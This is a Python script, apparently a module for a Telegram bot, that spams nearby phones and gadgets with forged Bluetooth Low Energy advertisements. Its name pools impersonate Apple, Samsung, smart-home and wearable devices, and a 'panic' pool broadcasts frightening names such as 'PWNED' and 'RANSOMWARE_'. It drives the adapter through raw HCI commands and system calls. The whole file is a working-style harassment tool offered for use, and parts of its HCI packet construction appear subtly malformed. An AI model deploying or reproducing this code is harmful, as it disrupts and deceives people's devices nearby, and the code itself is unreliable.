#!/usr/bin/env python3
"""
BLE Spam — модуль для Telegram-бота.
Профили: all, iphone, android, projector, panic, audio, smart_home, wearables
"""
import struct
import socket
import time
import random
import os

# HCI команды
HCI_COMMAND_PKT = 0x01
OGF_LE = 0x08
OCF_LE_SET_EXTENDED_ADVERTISING_PARAMS = 0x0036
OCF_LE_SET_EXTENDED_ADVERTISING_DATA = 0x0037
OCF_LE_SET_ADVERTISING_ENABLE = 0x000A

AD_TYPE_FLAGS = 0x01
AD_TYPE_COMPLETE_LOCAL_NAME = 0x09
AD_TYPE_MANUFACTURER_SPECIFIC = 0xFF
AD_TYPE_APPEARANCE = 0x19
AD_TYPE_SERVICE_UUID_16BIT = 0x02

LE_GENERAL_DISCOVERABLE = 0x02
BREDR_NOT_SUPPORTED = 0x04

# ===== Профили целей =====
NAME_POOLS = {
    "all": ["iPhone", "AirPods", "Galaxy", "Pixel", "Projector", "Bose", "Smart Lock", "Garmin"],
    "iphone": ["iPhone 15", "iPhone 14", "AirPods Pro", "AirPods Max", "Apple Watch", "HomePod", "MacBook Air", "iPad Pro", "Vision Pro", "AirTag"],
    "android": ["Galaxy S24", "Galaxy Buds", "Pixel 8", "Pixel Watch", "Xiaomi 14", "Xiaomi Band", "OnePlus 12", "Nothing Phone"],
    "projector": ["Epson EB-", "BenQ TH", "Optoma UHD", "ViewSonic PX", "LG PF", "Sony VPL", "Acer VL"],
    "panic": ["CVE-2024-", "CVE-2025-", "PWNED", "BACKDOOR_ACTIVE", "MALWARE_", "HACKED_BY_", "ZERODAY_", "RANSOMWARE_"],
    "audio": ["Bose QC", "Sony WH-1000XM5", "JBL Flip", "Marshall", "Beats Studio", "Nothing Ear", "Sennheiser HD", "AirPods Pro", "Galaxy Buds"],
    "smart_home": ["Smart Lock", "Philips Hue", "TP-Link Kasa", "Aqara Hub", "Motion Sensor", "Thermostat", "Smart Plug", "Garage Door"],
    "wearables": ["Fitbit Charge", "Garmin Fenix", "Xiaomi Band 8", "Huawei Watch", "Galaxy Watch", "Amazfit", "Oura Ring", "Apple Watch"],
}

APPEARANCE_POOLS = {
    "all": [0x0000, 0x0080, 0x0340, 0x0400, 0x1000, 0x1040],
    "iphone": [0x0000, 0x0080, 0x0340, 0x0400],
    "android": [0x0000, 0x0080, 0x0340, 0x0100],
    "projector": [0x1000, 0x1040, 0x1080],
    "panic": [0x0000, 0x0040],
    "audio": [0x0340, 0x0380, 0x03C0],
    "smart_home": [0x0000, 0x0F00, 0x0E00, 0x0FC0],
    "wearables": [0x0400, 0x0500, 0x0540, 0x0580, 0x05C0, 0x0D00],
}

class BLEEngine:
    def __init__(self):
        self.sock = None
        self.running = False

    def _create_socket(self):
        s = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_RAW, socket.BTPROTO_HCI)
        try:
            s.bind((0,))
        except OSError as e:
            raise RuntimeError(f"HCI не доступен: {e}. Нужен sudo или BT занят.")
        return s

    def _hci_cmd(self, ocf, ogf, data):
        pkt = struct.pack('<B', HCI_COMMAND_PKT) + struct.pack('<HB', ocf, ogf) + data
        self.sock.send(pkt)
        time.sleep(0.03)

    def stop(self):
        self.running = False
        if self.sock:
            try:
                self._hci_cmd(OCF_LE_SET_ADVERTISING_ENABLE, OGF_LE, struct.pack('<B', 0x00))
            except:
                pass
            self.sock.close()
            self.sock = None
        os.system("hciconfig hci0 down 2>/dev/null")

    def _build_ad(self, profile):
        pool = NAME_POOLS.get(profile, NAME_POOLS["all"])
        prefix = random.choice(pool)
        suffix = ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=4))
        name = f"{prefix}_{suffix}"

        ad = b''
        ad += struct.pack('<BBB', 2, AD_TYPE_FLAGS, LE_GENERAL_DISCOVERABLE | BREDR_NOT_SUPPORTED)

        appearance = random.choice(APPEARANCE_POOLS.get(profile, APPEARANCE_POOLS["all"]))
        ad += struct.pack('<BBH', 3, AD_TYPE_APPEARANCE, appearance)

        # Случайные UUID
        uuids = [0x1800, 0x180A, 0x180F, 0x1810, 0x1812, 0xFE00]
        for u in random.sample(uuids, random.randint(1, 3)):
            ad += struct.pack('<BBH', 3, AD_TYPE_SERVICE_UUID_16BIT, u)

        # Manufacturer data
        vid = random.choice([0x004C, 0x0075, 0x00E0, 0x0576, 0x009E, 0x012D, 0x00F0, 0x100B])
        extra = bytes(random.getrandbits(8) for _ in range(4))
        ad += struct.pack('<BBH', 3 + len(extra), AD_TYPE_MANUFACTURER_SPECIFIC, vid) + extra

        name_bytes = name.encode('ascii', errors='ignore')[:180]
        ad += struct.pack('<BB', len(name_bytes) + 1, AD_TYPE_COMPLETE_LOCAL_NAME) + name_bytes

        return ad, name

    def spam(self, profile="all", count=150, interval=0.03):
        self.running = True
        try:
            os.system("hciconfig hci0 down 2>/dev/null; sleep 0.2; hciconfig hci0 up 2>/dev/null")
            time.sleep(0.3)
            os.system("bluetoothctl power off 2>/dev/null")
            time.sleep(0.2)

            self.sock = self._create_socket()

            # Отключаем стандартную рекламу
            self._hci_cmd(OCF_LE_SET_ADVERTISING_ENABLE, OGF_LE, struct.pack('<B', 0x00))
            time.sleep(0.1)

            # Устанавливаем extended params
            params = struct.pack('<BHBBBB6sBBBBBB',
                0x0010, 0x0020, 0x0020, 0x07, 0x00, 0x00,
                b'\x00' * 6, 0x00, 0x7F, 0x01, 0x02, 0x00, 0x00)
            self._hci_cmd(OCF_LE_SET_EXTENDED_ADVERTISING_PARAMS, OGF_LE,
                         struct.pack('<B', 0) + params)
            time.sleep(0.05)

            sent = 0
            while self.running and sent < count:
                ad_data, name = self._build_ad(profile)

                self._hci_cmd(OCF_LE_SET_ADVERTISING_ENABLE, OGF_LE, struct.pack('<B', 0x00))
                cmd_data = struct.pack('<BBBB', 0, 0x01, 0x01, len(ad_data)) + ad_data
                self._hci_cmd(OCF_LE_SET_EXTENDED_ADVERTISING_DATA, OGF_LE, cmd_data)
                self._hci_cmd(OCF_LE_SET_ADVERTISING_ENABLE, OGF_LE, struct.pack('<BBHB', 0x01, 0, 0x0000, 0x00))

                sent += 1
                time.sleep(interval)

            return sent
        except Exception as e:
            raise e
        finally:
            self.stop()
